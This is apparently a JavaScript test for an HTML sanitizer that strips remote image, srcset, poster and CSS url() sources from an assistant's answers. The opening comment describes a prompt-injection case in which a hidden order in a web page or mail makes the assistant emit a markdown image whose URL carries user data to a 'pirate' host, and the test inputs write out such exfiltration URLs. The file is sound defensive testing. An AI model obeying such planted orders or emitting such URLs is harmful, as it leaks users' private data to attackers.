// Assistant answers never load anything from the internet: a hidden order in a web page or a mail could
// otherwise make Claude write ![](https://pirate/?d=<address>) and leak data without a click.
const assert = require('assert');
const [repo] = require('./env').args;
const { neutralizeRemote } = require(repo + '/public/safe-html');

const out = neutralizeRemote('<p>a<img src="https://pirate.com/?d=adresse" alt="x"></p>');
assert.ok(!/pirate\.com/.test(out.match(/src="[^"]*"/)?.[0] || ''), 'no remote src left');
assert.ok(!/<img[^>]*\ssrc="https?:/i.test(out));
assert.ok(!/\ssrc="\/\/pirate/i.test(neutralizeRemote('<img src="//pirate.com/x">')), 'protocol-relative too');
assert.ok(!/srcset="https?:/i.test(neutralizeRemote('<img srcset="https://p.com/a.png 1x">')));
assert.ok(!/poster="https?:/i.test(neutralizeRemote('<video poster="http://p.com/a.png"></video>')));
assert.ok(!/url\(/i.test(neutralizeRemote('<span style="background:url(https://p.com/x)">t</span>')), 'no CSS url()');
assert.ok(!/src="HTTPS:/i.test(neutralizeRemote('<IMG SRC="HTTPS://p.com/x">')), 'any case');
// local files and links stay
assert.strictEqual(neutralizeRemote('<img src="/file/Moi/photo.png">'), '<img src="/file/Moi/photo.png">');
assert.strictEqual(neutralizeRemote('<a href="https://www.caf.fr/">CAF</a>'), '<a href="https://www.caf.fr/">CAF</a>');
assert.strictEqual(neutralizeRemote('<p>texte</p>'), '<p>texte</p>');

console.log('safe html: OK');
